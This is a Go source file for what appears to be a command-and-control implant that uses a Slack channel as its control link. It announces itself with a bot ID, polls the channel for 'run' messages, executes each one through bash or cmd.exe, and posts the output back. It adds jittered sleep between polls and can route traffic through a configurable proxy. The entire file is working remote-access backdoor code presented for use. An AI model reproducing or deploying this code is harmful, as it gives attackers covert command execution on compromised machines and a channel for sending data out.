package main

import (
    "fmt"
    "math/rand"
    "os"
    "os/exec"
    "runtime"
    "strings"
    "time"

    "github.com/slack-go/slack"
)

const (
    SleepDuration = 5
)

var (
    CHANID      string
    SLACKTOKEN  string
    UUID        string
    PROXYURL    string
)

func handleSleep(sleep int) {
    rand.Seed(time.Now().UnixNano())
    min := 1
    max := 5
    num := rand.Intn(max - min) + min
    sleepWithJitter := sleep * num
    time.Sleep(time.Duration(sleepWithJitter) * time.Second)
}

func runCmd(cmd string) string {
    shell := "bash"
    shell_arg := "-c"

    if runtime.GOOS == "windows" {
        shell = "cmd.exe"
        shell_arg = "/C"
    }

    myCmd := exec.Command(shell, shell_arg, cmd)
    cmdOut, err := myCmd.CombinedOutput()
    output := string(cmdOut)
    if err != nil {
        output += "\nError: " + err.Error()
    }
    if len(output) > 3900 {
        output = output[:3900] + "\n...[truncated]"
    }
    return output
}

func postMsg(api *slack.Client, chan_id string, msg string) {
    channelID, timestamp, err := api.PostMessage(chan_id, slack.MsgOptionText(msg, false))
    if err != nil {
        fmt.Printf("%s\n", err)
        return
    }
    fmt.Printf("Message successfully sent to channel %s at %s\n", channelID, timestamp)
}

func main() {
    bot_id := UUID
    channel_id := CHANID
    slack_token := SLACKTOKEN

    api := slack.New(slack_token, slack.OptionAPIURL(PROXYURL+"/api/"))

    hello := "Hello, " + bot_id + " reporting for duty."
    postMsg(api,channel_id,hello)

    last := ""
    for true {
        historyParams := &slack.GetConversationHistoryParameters{ChannelID: channel_id, Limit: 2}
        history, err := api.GetConversationHistory(historyParams)
        if err != nil {
            fmt.Printf("%s\n", err)
            return
        }
        for _, data := range history.Messages {
            if strings.Contains(data.Text, bot_id + " exit") {
                os.Exit(0)
            } else if strings.Contains(data.Text, bot_id + " run ") {
                if strings.Compare(last,data.Text) != 0  {
                    cmd := strings.Replace(data.Text, bot_id + " run ","", -1)
                    output := runCmd(cmd)
                    fmt.Println("cmd: \n" + cmd)
                    fmt.Println("output: \n" + output)
                    postMsg(api, channel_id, output)
                    last = data.Text
                }
            }
        }
        handleSleep(SleepDuration)
    }
}
